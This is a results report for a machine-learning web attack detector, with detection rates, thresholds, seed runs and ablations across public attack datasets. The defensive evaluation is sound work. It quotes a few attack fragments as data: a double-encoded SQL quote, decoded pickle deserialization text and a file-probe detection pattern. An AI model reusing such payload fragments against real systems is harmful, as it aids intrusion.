# Model results: baseline v1 to v6

Results of steps M1–M3 of the [model plan](model-plan.md): v1 and v2 on 3 December 2026, v3 on
4 December 2026. The numbers come from `data/processed/model/baseline-v{1,2,3}/manifest.json`,
`.../eval/manifest.json` and `data/processed/model/threshold-methods-v1/manifest.json`. The
[seed runs](#seed-runs) come from `data/processed/model/seeds-v{2,3}/manifest.json`, and the
[ablations](#ablations-one-change-at-a-time) from `data/processed/model/ablation-v3-*/` and
`data/processed/model/ablations-v3/manifest.json`, and [step B1](#step-b1-http-urls-and-standard-header-values)
from `data/processed/model/b1-*/manifest.json`, and [steps B2 and B3](#steps-b2-and-b3-a-threshold-for-each-location-long-values-in-parts)
from `data/processed/model/b2-*/` and `b3-*/`, and [step B4](#step-b4-attack-data-for-deserialization-cmdi-and-log4shell)
from `data/processed/model/b4-*/manifest.json`. [Baseline v4](#baseline-v4) (6 December 2026)
comes from `data/processed/model/baseline-v4/`, `seeds-v4/` and the `v4-*` folders,
[B3 on v4](#step-b3-on-v4-long-values-in-parts) from `b3-*-v4/` and `b3-jndi-*`, the
[deserialization rule](#deserialization-rule) from `deser-rule-v1/`, the
[threshold method](#threshold-method-and-v41) from `v4-request-vs-distinct/` and
`deser-rule-v1-request/`, the [ECML false alarms](#ecml-false-alarms) from
`ecml-false-alarms-v4/`, and [step B5](#step-b5-more-varied-normal-values) from
`data/processed/common/b5-normal-values-v1/`, `training-set-v5/`, `seeds-v5/`, `v5-vs-v4*/`,
`b5-check-set/`, `cnn-v5/`, `cnn-v5-vs-v1/` and `v5-cnn-combo/`. [Baseline v5](#baseline-v5)
(7 December 2026) comes from `baseline-v5/`, `threshold-methods-v3/`, `deser-rule-v1-v5/` and
`openappsec-compare-v5-rules/`. [Step B6](#step-b6-line-breaks-and-syntax-gaps) and
[baseline v6](#baseline-v6) (9 December 2026) come from `data/processed/common/b6-attack-values-v1/`,
`training-set-v6/`, `seeds-v6/`, `v6-vs-v5*/`, `b6-check-set/`, `b4-check-set-v6/`,
`b5-check-set-v6/`, `baseline-v6/`, `deser-rule-v1-v6/`, `openappsec-compare-v6-rules/` and
`error-analysis-v6/`; the [stricter deserialization rule](#a-stricter-deserialization-rule) from
`deser-strict-v1/`, the [site profile](#site-profile-stage-2-prototype) from
`site-profile-v1/` and `site-profile-v2/`, and [site profile v2](#site-profile-v2) from
`site-profile-data-v1/`, `site-profile-eval-v1/`, `site-profile-sim-v1/`,
`site-profile-testsets-v1/`, `site-profile-testsets-explain-v1/` and `site-profile-openappsec-v1/`.

## How to read the tables

- **Detection** and **false alarms** are per request, at the threshold from validation (1%
  false alarms on untouched validation requests). The test sets never set a threshold.
- **AUC** is the ROC AUC per request (normal against attack).
- **At 1% on the set** uses a threshold set on that test set. It only compares the ranking,
  for example with the TUNA baseline. It is not a fair result.
- Option A scores only the `User-Agent` header. Option B scores all headers except the fixed
  browser headers. Option C scores all headers.
- v3 sets its thresholds with the "distinct" method: each distinct value of the
  highest-scoring field counts once (see [Thresholds](#thresholds)).
- **OR rule:** an alarm when the model or the sensitive-path rule (`scripts/path_rules.py`)
  flags the request.

## Summary (v3, option C)

From v3, option C (all headers) is the main result. The v2 column is option C of v2, so both
columns score the same headers. Detection / false alarms at the validation threshold. These are
the numbers of one model each (`baseline-v2`, `baseline-v3`: seed 2026) on the whole test sets.
The means of 5 seeds are in [seed runs](#seed-runs), and the open-appsec comparison uses samples
of the test sets, so the same rate can differ a little there (ECML false alarms: 11.8% here,
11.11% as the seed mean, 11.9% on the open-appsec sample).

| Test set | v2 C | v3 C | v3 C AUC (v2) | v3 C at 1% on the set (v2) | v3 B | v3 C OR rule |
|---|---|---|---|---|---|---|
| Injected test (81 open-appsec sites) | 96.5% / 0.09% | 99.1% / 0.2% | 0.999 (0.988) | – | 99.2% / 0.4% | – |
| ModSec-WP | 78.4% / 0.04% | 91.9% / 0.4% | 0.977 (0.981) | 92.6% (84.4%) | 92.3% / 0.5% | 91.9% / 0.4% |
| ECML/PKDD 2007 | 85.5% / 3.6% | 93.0% / 11.8% | 0.962 (0.944) | 76.8% (71.2%) | 90.0% / 11.8% | 93.1% / 14.1% |
| SR-BH 2020, X-WAD labels | 33.2% / 0.2% | 73.5% / 3.9% | 0.894 (0.367) | 30.9% (33.2%) | 74.4% / 4.2% | 74.0% / 4.0% |
| SR-BH 2020, original labels | 37.5% / 4.9% | 75.3% / 19.3% | 0.831 (0.456) | 12.1% (12.1%) | 76.2% / 19.6% | 75.9% / 19.4% |
| ATRDF | 32.7% / 0% | 37.7% / 0.01% | 0.791 (0.664) | 38.8% (32.7%) | 38.0% / 0.2% | 37.7% / 0.01% |
| CSIC 2010 | 15.2% / 0% | 19.4% / 0.02% | 0.610 (0.606) | 21.1% (21.2%) | 19.6% / 0.03% | 24.3% / 0.02% |
| ModSecurity logs (attacks only, body logged) | 8.3% | 29.8% | – | – | 32.3% | 91.5% |

Validation (option C, threshold 2.173): detection 98.61%, false alarms 0.45% on untouched
requests and 0.43% on swap requests, AUC 0.9987. v2 option C: 96.31%, 0.35%, 0.23%, AUC 0.9858.

Against the v2 main result (option B, [v2 summary](#v2-summary-option-b)), v3 option C finds
more on every set: ModSec-WP 91.9% (80.3%), ECML 93.0% (87.7%), SR-BH X-WAD 73.5% (72.6%), ATRDF
37.7% (34.2%), CSIC 19.4% (19.1%), ModSecurity logs 29.8% (14.9%), or 91.5% with the rule.

Read the gains with care:

- **One run is not enough to compare versions on the test sets.** A second v3 training with
  almost the same data gave other test results (see [Two v3 runs](#two-v3-runs)).
- Part of the gain comes with more false alarms: ECML 3.6% → 11.8%, the injected test 0.09% →
  0.2%, ModSec-WP 0.04% → 0.4%.
- The ranking (AUC) is better on every set except ModSec-WP (0.981 → 0.977). The largest gain
  is SR-BH (0.367 → 0.894): `Accept: */*` broke option C of v2.
- At 1% false alarms set on each test set, v3 is better on ModSec-WP (84.4% → 92.6%), ECML
  (71.2% → 76.8%) and ATRDF (32.7% → 38.8%), worse on SR-BH (33.2% → 30.9%), and the same on
  CSIC (21.2% → 21.1%).

### Per attack type (option C, v2 → v3)

| Test set | Types |
|---|---|
| SR-BH (X-WAD) | sqli 44.6% → 89.6%; cmdi 64.7% → 92.0%; crlf 7.2% → 82.4%; path-traversal 93.2% → 93.8%; other 3.2% → 18.6%; X-WAD rows 20.0% → 68.2% |
| ECML/PKDD | ldapi 79.6% → 98.8%; sqli 82.0% → 92.2%; cmdi 69.1% → 77.7%; path-traversal 85.5% → 89.7%; ssi 91.3% → 94.3%; xpathi 97.1% → 100%; xss 97.4% → 99.8% |
| ModSec-WP | other 0% → 99.1%; cmdi 19.2% → 48.4%; path-traversal 94.9% → 97.5%; sqli 94.0% → 95.7%; xss 82.3% → 83.2% |
| ATRDF | cmdi 46.9% → 74.1%; sqli 43.1% → 52.8%; log4shell 0.06% → 1.7%; no change: xss 50.0%, path-traversal 100%, crlf and other about 0% |
| ModSecurity logs | sqli 67.5% → 93.0%; cmdi 20.2% → 63.9%; xss 67.5% → 78.2%; path-traversal 74.2% → 75.4%; other (file probes) 2.9% → 22.5%, and 94.7% with the rule |

### Thresholds

False alarms on the 15,000 untouched validation requests, per option.

| Model | Method | A | B | C | False alarms A / B / C |
|---|---|---|---|---|---|
| v2 | request (used) | 1.936 | 1.936 | 2.986 | 0.45% / 0.45% / 0.35% |
| v2 | distinct | 2.890 | 2.950 | 3.900 | 0.36% / 0.35% / 0.02% |
| v3 | request | 1.508 | 1.508 | 1.508 | 0.88% / 0.88% / 0.88% |
| v3 | distinct (used) | 1.810 | 1.872 | 2.173 | 0.58% / 0.57% / 0.45% |

- The thresholds of v2 and v3 are on different score scales, so compare only the false alarms.
- A result below 1% with the request method means a tie: many requests have exactly the score of
  the common value that set the threshold.
- With the request method, v3 gets the same threshold for A, B and C (1.508): one value sets it
  again. The distinct method avoids this.
- At the distinct threshold, one common value is still above it: the cookie value `%2F` (31
  requests, see change 7 below).

## What each v3 change did

The nine changes were trained together, so the effect of one change cannot be separated
exactly. The table gives the measured signs. Later, [step A](#ablations-one-change-at-a-time) measured each
change alone, with 5 seeds.

| # | Change | Result |
|---|---|---|
| 1 | Distinct threshold | Works: 0.45–0.58% request false alarms on validation, no tied threshold. For v2 it would have raised the thresholds (C 2.986 → 3.900), so it alone would not have fixed option C of v2 |
| 2 | Option C as the main result | Works: `Accept: */*` gets −2.88 (v2 +2.99). Header attacks in the injected test 96.9% → 99.4%; SR-BH option C 33.2% → 73.5%. ATRDF log4shell is still missed (finding 2 below) |
| 3 | Sensitive-path rule | Helps: ModSecurity logs 29.8% → 91.5% (file probes 94.7%), CSIC 19.4% → 24.3%. False alarms: 0% on open-appsec validation, CSIC and ATRDF; 0.01% ModSec-WP; 0.08% SR-BH (X-WAD); but 2.6% on ECML (finding 5) |
| 4 | URL values in training | No effect on the target: the cookie value `http://www.example.com` gets 3.95 (v2 2.33). The added URL values are almost all `https://` (finding 1) |
| 5 | Swap values in training | No problem seen: swap false alarms 0.43% against 0.45% on untouched validation requests. Not measured alone |
| 6 | Type cap 25% | Probably helps: path traversal gets the factor 0.63, the rare types 2.55. cmdi and crlf rose on every set (SR-BH crlf 7.2% → 82.4%, ModSec-WP cmdi 19.2% → 48.4%, ATRDF cmdi 46.9% → 74.1%). Not measured alone |
| 7 | Decoding passes and length | Not as planned: the weights are −0.89 (0 passes), −0.25 (1 pass) and −1.81 (2 passes). So a double-encoded attack gets no extra score (`%2527` 7.71, `'` 8.15), and one extra pass makes the cookie value `%2F` a false alarm (2.93). The length weight is +3.48 |
| 8 | base64 | Works, but no gain: 37,975 decoded normal fields went into training, and the ATRDF pickle cookies give `builtins import os from collections import namedtuple`. The training data has no deserialization payloads, so this text gets −2.45 |
| 9 | Grid | Small gain: 98.99% against 98.73% for the setting nearest to v2 (validation, 1% false alarms). The chosen weight sqrt(copies) gives a common normal value much more weight than 1 + ln(copies); this is probably what fixed `*/*` |

## Two v3 runs

v3 was trained two times. The first run used a training set with 18 fewer base64 fields (a bug,
see [Problems](#problems-during-the-v3-run)). With 18 more fields, the seeded shuffle gives a
completely different order of the training fields, so the second run is like a run with another
random seed. The tables above are from the second run.

| Result (option C) | Run 1 | Run 2 |
|---|---|---|
| Threshold | 1.497 | 2.173 |
| Validation detection / false alarms | 98.45% / 0.67% | 98.61% / 0.45% |
| ModSec-WP | 82.5% / 0.4% | 91.9% / 0.4% |
| ModSec-WP "other" | 5.5% | 99.1% |
| ECML/PKDD 2007 | 93.0% / 14.6% | 93.0% / 11.8% |
| SR-BH 2020, X-WAD labels | 72.9% / 3.9% | 73.5% / 3.9% |
| ATRDF | 34.8% / 0.01% | 37.7% / 0.01% |
| ATRDF cmdi | 46.9% | 74.1% |
| CSIC 2010 | 19.5% / 0.03% | 19.4% / 0.02% |

Validation stays almost the same, but some test results change a lot. A group of similar
attacks (for example the 1,892 ModSec-WP "other" requests) can sit near the threshold, so a small
change of the model moves all of them. So a difference of a few points between two versions on
one test set is not a reliable result. To compare versions well, train each version with several
seeds and give the range.

## Seed runs

Step 1 of the [improvement plan](improvement-plan.md), on 4 December 2026. We trained v2 and v3
each with 5 seeds (2026–2030), with the setting of each baseline and no grid (see the
[test method](model-plan.md#test-method-seed-runs)). The seed changes only the training order
and the `random_state` of the model. Each seed gets its own thresholds on validation. The
numbers come from `data/processed/model/seeds-v2/manifest.json` and
`data/processed/model/seeds-v3/manifest.json`.

Seed 2026 gives exactly baseline-v2 and baseline-v3: the same coefficients, the same thresholds,
and the same test results (86 numbers for v2 and 93 for v3, no difference).

Each cell gives the mean over the 5 seeds, then the lowest and the highest value, in %. AUC is
not in %.

### Option C

v2 uses its threshold method (request), v3 uses its method (distinct).

| Test set | Detection v2 | Detection v3 | False alarms v2 | False alarms v3 | AUC v2 | AUC v3 |
|---|---|---|---|---|---|---|
| Validation | 96.48 (96.00–97.49) | 98.37 (97.76–98.61) | 0.32 (0.24–0.41) | 0.76 (0.45–1.61) | 0.9863 (0.9846–0.9898) | 0.9986 (0.9980–0.9988) |
| Injected test | 96.60 (95.71–97.87) | 98.77 (98.11–99.07) | 0.11 (0.06–0.23) | 0.24 (0.17–0.28) | 0.9879 (0.9851–0.9922) | 0.9993 (0.9990–0.9995) |
| CSIC 2010 | 15.01 (14.04–16.39) | 18.68 (17.34–19.57) | 0.00 (0.00–0.01) | 0.02 (0.01–0.03) | 0.6087 (0.6064–0.6136) | 0.6117 (0.6048–0.6249) |
| SR-BH 2020 | 42.16 (32.33–72.61) | 73.82 (72.37–75.27) | 7.22 (3.91–18.63) | 19.01 (18.67–19.33) | 0.4846 (0.4146–0.6952) | 0.8314 (0.8281–0.8369) |
| SR-BH 2020, X-WAD labels | 38.48 (28.27–70.84) | 72.09 (70.70–73.51) | 0.88 (0.11–3.85) | 3.90 (3.85–4.06) | 0.4143 (0.3202–0.7098) | 0.8994 (0.8940–0.9064) |
| ECML/PKDD 2007 | 86.30 (84.00–90.17) | 92.43 (91.48–93.03) | 3.99 (3.19–6.10) | 11.11 (8.64–13.68) | 0.9459 (0.9412–0.9544) | 0.9603 (0.9577–0.9625) |
| ModSec-WP | 78.69 (78.18–79.78) | 91.58 (90.26–92.73) | 0.05 (0.04–0.07) | 0.34 (0.16–0.55) | 0.9804 (0.9787–0.9814) | 0.9777 (0.9746–0.9806) |
| ATRDF 2023 | 32.98 (32.64–34.11) | 35.27 (34.29–37.73) | 0.00 (0.00–0.00) | 0.00 (0.00–0.01) | 0.6649 (0.6632–0.6706) | 0.7979 (0.7690–0.8609) |
| ModSecurity logs (body logged) | 8.50 (5.80–12.47) | 25.85 (17.09–31.09) | – | – | – | – |

### Option B

| Test set | Detection v2 | Detection v3 | False alarms v2 | False alarms v3 | AUC v2 | AUC v3 |
|---|---|---|---|---|---|---|
| Validation | 98.19 (98.05–98.32) | 98.56 (97.93–98.83) | 0.45 (0.45–0.45) | 0.95 (0.57–1.67) | 0.9973 (0.9972–0.9974) | 0.9986 (0.9981–0.9988) |
| Injected test | 98.57 (98.48–98.67) | 98.98 (98.48–99.19) | 0.27 (0.25–0.29) | 0.36 (0.28–0.44) | 0.9986 (0.9986–0.9987) | 0.9994 (0.9991–0.9995) |
| CSIC 2010 | 19.09 (18.99–19.18) | 19.02 (17.86–19.84) | 0.02 (0.02–0.03) | 0.03 (0.01–0.05) | 0.6087 (0.6064–0.6136) | 0.6117 (0.6048–0.6249) |
| SR-BH 2020 | 74.24 (73.78–74.46) | 74.61 (72.76–76.24) | 19.08 (18.93–19.20) | 19.34 (18.75–20.23) | 0.8200 (0.8154–0.8251) | 0.8315 (0.8281–0.8373) |
| SR-BH 2020, X-WAD labels | 72.51 (72.01–72.69) | 72.82 (71.07–74.35) | 3.88 (3.87–3.89) | 4.17 (3.85–5.09) | 0.8760 (0.8698–0.8838) | 0.8995 (0.8943–0.9069) |
| ECML/PKDD 2007 | 88.06 (87.72–88.32) | 89.47 (88.06–91.16) | 7.78 (6.80–8.34) | 11.58 (7.98–15.28) | 0.9416 (0.9404–0.9437) | 0.9367 (0.9350–0.9390) |
| ModSec-WP | 81.02 (80.31–81.53) | 92.08 (90.92–93.52) | 0.23 (0.09–0.41) | 0.42 (0.21–0.58) | 0.9804 (0.9787–0.9814) | 0.9777 (0.9746–0.9806) |
| ATRDF 2023 | 34.32 (34.21–34.43) | 35.47 (34.24–37.96) | 0.01 (0.00–0.02) | 0.05 (0.00–0.19) | 0.7491 (0.7465–0.7520) | 0.7980 (0.7652–0.8512) |
| ModSecurity logs (body logged) | 21.47 (14.58–27.14) | 29.62 (25.71–32.86) | – | – | – | – |

### Both threshold methods (option C)

Detection / false alarms. The manifests have both methods for each seed, so v2 with the distinct
method needed no extra run.

| Test set | v2 request | v2 distinct | v3 request | v3 distinct |
|---|---|---|---|---|
| Validation | 96.48 (96.00–97.49) / 0.32 (0.24–0.41) | 93.75 (92.72–94.63) / 0.02 (0.02–0.02) | 98.54 (97.53–98.99) / 0.77 (0.42–0.98) | 98.37 (97.76–98.61) / 0.76 (0.45–1.61) |
| Injected test | 96.60 (95.71–97.87) / 0.11 (0.06–0.23) | 93.03 (92.01–93.92) / 0.04 (0.03–0.05) | 98.93 (97.92–99.32) / 0.37 (0.27–0.46) | 98.77 (98.11–99.07) / 0.24 (0.17–0.28) |
| CSIC 2010 | 15.01 (14.04–16.39) / 0.00 (0.00–0.01) | 11.76 (9.99–13.21) / 0.00 (0.00–0.00) | 19.06 (16.64–19.91) / 0.03 (0.01–0.06) | 18.68 (17.34–19.57) / 0.02 (0.01–0.03) |
| SR-BH 2020 | 42.16 (32.33–72.61) / 7.22 (3.91–18.63) | 27.35 (25.30–29.43) / 3.16 (2.84–3.54) | 74.81 (72.03–77.28) / 19.77 (18.60–21.43) | 73.82 (72.37–75.27) / 19.01 (18.67–19.33) |
| SR-BH 2020, X-WAD labels | 38.48 (28.27–70.84) / 0.88 (0.11–3.85) | 23.77 (21.91–25.72) / 0.08 (0.07–0.10) | 73.01 (70.38–75.31) / 4.69 (3.84–6.31) | 72.09 (70.70–73.51) / 3.90 (3.85–4.06) |
| ECML/PKDD 2007 | 86.30 (84.00–90.17) / 3.99 (3.19–6.10) | 78.08 (75.51–80.64) / 1.88 (1.57–2.45) | 93.61 (91.07–95.45) / 15.28 (7.90–21.56) | 92.43 (91.48–93.03) / 11.11 (8.64–13.68) |
| ModSec-WP | 78.69 (78.18–79.78) / 0.05 (0.04–0.07) | 76.35 (75.70–77.13) / 0.04 (0.04–0.04) | 92.11 (88.87–93.94) / 1.14 (0.16–4.16) | 91.58 (90.26–92.73) / 0.34 (0.16–0.55) |
| ATRDF 2023 | 32.98 (32.64–34.11) / 0.00 (0.00–0.00) | 29.08 (26.60–32.04) / 0.00 (0.00–0.00) | 35.90 (34.22–38.98) / 0.24 (0.00–1.16) | 35.27 (34.29–37.73) / 0.00 (0.00–0.01) |
| ModSecurity logs (body logged) | 8.50 (5.80–12.47) / – | 5.24 (5.13–5.35) / – | 30.75 (22.93–37.74) / – | 25.85 (17.09–31.09) / – |

### Path rule (v3, option C)

The path rule has no seeds. "Model OR rule" uses the distinct threshold.

| Test set | Rule detection | Rule false alarms | Model OR rule detection | Model OR rule false alarms |
|---|---|---|---|---|
| Validation | 0.23 | 0.00 | 98.39 (97.77–98.63) | 0.76 (0.45–1.61) |
| Injected test | 0.25 | 0.00 | 98.77 (98.11–99.07) | 0.24 (0.17–0.28) |
| CSIC 2010 | 4.95 | 0.00 | 23.63 (22.29–24.52) | 0.02 (0.01–0.03) |
| SR-BH 2020 | 0.69 | 0.07 | 74.49 (73.04–75.95) | 19.07 (18.74–19.40) |
| SR-BH 2020, X-WAD labels | 0.53 | 0.08 | 72.61 (71.21–74.03) | 3.98 (3.93–4.14) |
| ECML/PKDD 2007 | 2.53 | 2.59 | 92.62 (91.70–93.20) | 13.41 (11.00–15.90) |
| ModSec-WP | 0.00 | 0.01 | 91.58 (90.26–92.73) | 0.35 (0.18–0.56) |
| ATRDF 2023 | 0.00 | 0.00 | 35.27 (34.29–37.73) | 0.00 (0.00–0.01) |
| ModSecurity logs (body logged) | 80.19 | – | 90.78 (88.61–91.53) | – |

### Seed-run findings

- **v3 finds more than v2 with option C.** On every test set, the lowest v3 detection is higher
  than the highest v2 detection, except SR-BH (one v2 seed, see below). But v3 also gives more
  false alarms: SR-BH 19.0% against 7.2%, ECML 11.1% against 4.0%. AUC does not depend on the
  threshold: v3 is higher on the injected test, SR-BH, ECML and ATRDF. On ModSec-WP and CSIC the
  AUC ranges of v2 and v3 overlap.
- **With option B, the gain of v3 is small.** Only ModSec-WP is clearly better (81.0% → 92.1%).
  On the other test sets the detection ranges of v2 and v3 overlap. So most of the option C gain
  probably comes from the threshold: v2 C had the `*/*` problem.
- **v2 option C is not stable.** On SR-BH, seed 2027 finds 72.6% with 18.6% false alarms. The
  other 4 seeds find 32–38% with 3.9–4.9% false alarms. Its validation threshold is lower (2.33
  against 2.88–3.15). The v2 C threshold sits on the score of one common value (`Accept: */*`),
  so a small change moves many SR-BH requests across it. With the distinct method, v2 SR-BH stays
  at 25–29%.
- **The spread of v3** (highest minus lowest detection, option C): validation 0.9 points,
  injected test 1.0, CSIC 2.2, SR-BH 2.9, ECML 1.6, ModSec-WP 2.5, ATRDF 3.4, ModSecurity logs
  14.0. Per attack type it is larger: ATRDF cmdi 46.9–74.1%, ModSec-WP cmdi 41.8–57.5%. The ECML
  false alarms go from 8.6% to 13.7%.
- **The distinct threshold can give more than 1% false alarms** on untouched validation requests:
  0.45–1.61% for v3 (seed 2028: 1.61%).
- **The first v3 run is outside the seed range.** It found 82.5% on ModSec-WP ("other" 5.5%). The 5
  seeds find 90.3–92.7% ("other" 93.5–99.8%). That run used a training set with 18 fewer fields.
  So either these 18 fields matter, or 5 seeds do not show all possible results. We cannot tell
  which.
- **The path rule** adds the most on the ModSecurity logs: the rule alone finds 80.2%, the model
  25.9%, and both together 90.8%. On ECML the rule alone gives 2.6% false alarms (the `db-dump`
  pattern), and model OR rule gives 13.4% against 11.1% for the model.
- **For the next changes:** with v3, a gain of less than about 1 point on validation, 2 points on
  ECML, or 3 points on CSIC, SR-BH, ModSec-WP or ATRDF, is inside the seed spread. On the ModSecurity logs,
  even 14 points are inside it.

## Ablations (one change at a time)

Step A of the [improvement plan](improvement-plan.md), 4 December 2026. Each run is the v3 preset
with one change turned off. All runs use the v3 cache and the same 5 seeds (2026–2030) as
`seeds-v3`. The numbers come from `data/processed/model/ablation-v3-*/manifest.json` and
`data/processed/model/ablations-v3/manifest.json` (`scripts/compare_ablations.py`).

How to read the tables:

- The **effect** of a v3 change is v3 minus the run without it, for each seed, in points. A
  positive detection effect: with the change, the model finds more attacks. A positive
  false-alarm effect: with the change, the model gives more false alarms.
- Each cell gives the mean of the 5 differences, the lowest and the highest difference, and the
  number of seeds that have the sign of the mean.
- **Bold** means "clear": at least 4 of 5 seeds have the sign of the mean, and the mean is larger
  than the v3 seed spread on that set (the last row). All other effects are "not measurable",
  also when all 5 seeds agree.
- Only validation may choose a setting. The test sets show an effect, but they do not choose.
- The threshold method needs no run: its row is distinct minus request, inside `seeds-v3`.
  Options B and C and the path rule need no run either, because each manifest has them.

### The runs

| Run | The v3 change that the run turns off | Training rows | Time | Memory peak |
|---|---|---|---|---|
| `no-url` | URL values: 41,214 training rows of origin `url-value` | 1,582,446 | 713 s | not known |
| `no-swap` | Swap values: 88,885 training rows of origin `swap` | 1,534,775 | 734 s | not known |
| `no-typecap` | Type cap 25% (the run has no cap) | 1,623,660 | 749 s | 5.07 GB, swap 0.005 GB |
| `no-passes` | Decoding-pass feature (3 columns set to 0) | 1,623,660 | 794 s | 5.11 GB, swap 0.02 GB |
| `no-length` | Length feature (1 column set to 0) | 1,623,660 | 781 s | 5.67 GB, swap 0.01 GB |
| `no-base64` | base64 (see below) | 1,585,685 | 701 s | 5.70 GB, swap 0.002 GB |
| `log-weight` | Normal weight sqrt(copies); the run uses the v2 weight 1 + ln(copies) | 1,623,660 | 770 s | 5.72 GB, swap 0 |
| `alpha-2e-6` | alpha 1e-6; the run uses the v2 alpha 2e-6 | 1,623,660 | 754 s | 5.09 GB, swap 0.005 GB |
| `fa-trio` | Swap values, the sqrt weight and alpha 1e-6 together | 1,534,775 | 859 s | 5.97 GB, swap 0.03 GB |

The base64 run removes two things: the 37,975 training rows of decoded normal base64 text (origin
`base64-decoded`), and, at scoring time, the decoded text as an extra scored value.

The v3 training set has 168,074 more normal rows than the v2 set (exactly the three origins:
41,214 + 88,885 + 37,975) and the same 177,770 attack rows. So these runs and the threshold
method cover all differences between the v2 and the v3 model.

The time is the run time in the manifest. Building the cache took 159 s; all runs together took
about 2 hours. The memory peak (10^9 bytes) includes the file cache. The first two runs had no
working memory limit (see [Problems](#problems-during-the-ablations)), so their memory peak is
not known.

### Option C

The effect of each v3 change, in points.

| v3 change | Validation det. | Validation FA | Injected test det. | ModSec-WP det. | ECML FA | SR-BH X-WAD det. | ATRDF det. | ModSecurity logs det. | ModSecurity logs, model OR rule |
|---|---|---|---|---|---|---|---|---|---|
| URL values (training) | −0.23 (−1.07 to +0.08) 3/5 | −0.32 (−1.32 to +0.24) 3/5 | −0.24 (−1.14 to +0.18) 3/5 | +1.76 (−2.27 to +8.40) 2/5 | −2.02 (−8.67 to +1.94) 3/5 | −1.32 (−5.88 to +1.28) 4/5 | −0.98 (−6.51 to +2.88) 3/5 | −6.99 (−36.95 to +2.49) 3/5 | −1.03 (−5.36 to +0.28) 2/5 |
| Swap values (training) | +0.02 (−0.20 to +0.22) 2/5 | −0.24 (−1.00 to +1.24) 3/5 | +0.04 (−0.23 to +0.39) 3/5 | **+7.34 (+3.69 to +8.82) 5/5** | +1.94 (−0.76 to +3.89) 4/5 | +0.39 (−1.59 to +2.48) 2/5 | +0.53 (−0.26 to +2.82) 3/5 | −1.00 (−12.75 to +6.45) 3/5 | −0.27 (−2.22 to +0.57) 3/5 |
| Type cap 25% | −0.26 (−0.42 to −0.14) 5/5 | −0.58 (−1.21 to +0.18) 4/5 | −0.26 (−0.44 to −0.14) 5/5 | **+4.18 (+0.16 to +9.01) 5/5** | −0.45 (−2.64 to +2.34) 4/5 | −0.41 (−0.74 to −0.07) 5/5 | +0.28 (−0.52 to +2.46) 2/5 | −3.58 (−13.17 to +1.05) 4/5 | +0.25 (−0.39 to +1.98) 1/5 |
| Decoding-pass feature | −0.01 (−0.19 to +0.29) 3/5 | −0.15 (−1.28 to +0.19) 2/5 | −0.07 (−0.29 to +0.19) 3/5 | +0.08 (−0.44 to +0.94) 3/5 | +0.40 (−1.40 to +3.55) 3/5 | −0.19 (−0.62 to +0.37) 3/5 | −0.67 (−3.20 to +0.18) 2/5 | −0.29 (−1.13 to +0.56) 3/5 | −0.03 (−0.15 to +0.09) 3/5 |
| Length feature | +0.09 (−0.08 to +0.30) 2/5 | +0.09 (−0.25 to +1.00) 1/5 | +0.05 (−0.09 to +0.18) 3/5 | −0.06 (−0.28 to +0.24) 3/5 | −0.62 (−1.19 to +0.09) 4/5 | −0.27 (−0.84 to +0.06) 4/5 | +0.67 (−0.02 to +3.09) 4/5 | −1.90 (−8.27 to +2.15) 4/5 | −0.50 (−2.31 to +0.15) 4/5 |
| base64 (training rows and scoring) | +0.04 (−0.36 to +0.51) 3/5 | −0.49 (−1.40 to +0.09) 3/5 | +0.04 (−0.28 to +0.40) 2/5 | −0.02 (−2.32 to +3.44) 3/5 | +0.10 (−2.44 to +3.00) 3/5 | −0.75 (−2.42 to +1.39) 4/5 | −1.07 (−3.61 to +3.05) 3/5 | +0.89 (−10.55 to +12.71) 2/5 | +0.79 (+0.28 to +1.30) 5/5 |
| Normal weight sqrt (v2: log) | +0.23 (+0.12 to +0.35) 5/5 | +0.35 (+0.02 to +1.22) 5/5 | +0.16 (+0.04 to +0.29) 5/5 | +1.04 (+0.03 to +3.89) 5/5 | +0.74 (+0.07 to +1.13) 5/5 | +0.15 (−0.20 to +0.47) 4/5 | +0.84 (+0.15 to +3.01) 5/5 | +1.95 (+0.38 to +4.94) 5/5 | +0.69 (+0.12 to +2.57) 5/5 |
| alpha 1e-6 (v2: 2e-6) | +0.47 (+0.32 to +0.68) 5/5 | +0.23 (−0.05 to +1.00) 2/5 | +0.45 (+0.24 to +0.68) 5/5 | **+3.13 (+0.68 to +7.71) 5/5** | +2.84 (+1.17 to +4.35) 5/5 | +0.70 (+0.43 to +0.93) 5/5 | +0.90 (+0.05 to +3.06) 5/5 | +10.91 (+6.48 to +12.84) 5/5 | +0.99 (+0.29 to +2.88) 5/5 |
| Swap + sqrt + alpha 1e-6 together | **+7.17 (+4.70 to +9.58) 5/5** | +0.74 (+0.43 to +1.59) 5/5 | **+7.78 (+5.58 to +9.81) 5/5** | **+16.10 (+14.35 to +17.96) 5/5** | **+9.73 (+7.13 to +12.42) 5/5** | **+52.65 (+49.83 to +57.06) 5/5** | **+6.76 (+5.17 to +8.02) 5/5** | **+20.04 (+11.43 to +25.46) 5/5** | **+4.82 (+2.60 to +5.72) 5/5** |
| Distinct threshold (v2: request) | −0.17 (−0.38 to +0.23) 4/5 | −0.01 (−0.43 to +1.19) 4/5 | −0.15 (−0.33 to +0.19) 4/5 | −0.52 (−2.05 to +1.39) 4/5 | −4.17 (−9.72 to +0.74) 4/5 | −0.92 (−1.80 to +0.32) 4/5 | −0.63 (−1.25 to +0.07) 4/5 | −4.90 (−12.02 to +1.00) 4/5 | – |
| v3 seed spread | 0.85 | 1.16 | 0.96 | 2.47 | 5.04 | 2.81 | 3.44 | 14.00 | 2.92 |

### Option B

| v3 change | Validation det. | Validation FA | ModSec-WP det. | ECML FA | ECML det. | SR-BH X-WAD det. | ATRDF det. |
|---|---|---|---|---|---|---|---|
| URL values (training) | −0.25 (−0.99 to +0.22) 4/5 | −0.46 (−1.29 to +0.26) 4/5 | −0.34 (−2.99 to +5.37) 4/5 | −1.43 (−9.03 to +2.65) 3/5 | −0.67 (−2.91 to +1.40) 3/5 | −1.36 (−6.05 to +1.18) 4/5 | −1.53 (−6.64 to +2.71) 3/5 |
| Swap values (training) | −0.06 (−0.42 to +0.33) 3/5 | −0.59 (−1.41 to +1.03) 4/5 | **+3.60 (−1.02 to +7.62) 4/5** | +0.73 (−3.21 to +5.07) 4/5 | −0.06 (−1.45 to +1.07) 2/5 | +0.26 (−1.88 to +2.70) 2/5 | −0.22 (−2.35 to +1.49) 3/5 |
| Type cap 25% | −0.28 (−0.44 to −0.15) 5/5 | −0.65 (−1.18 to +0.00) 4/5 | +1.83 (−0.55 to +8.04) 3/5 | −0.92 (−2.43 to +0.14) 4/5 | −0.19 (−0.88 to +0.20) 3/5 | −0.46 (−0.87 to −0.24) 5/5 | −0.45 (−0.72 to −0.18) 5/5 |
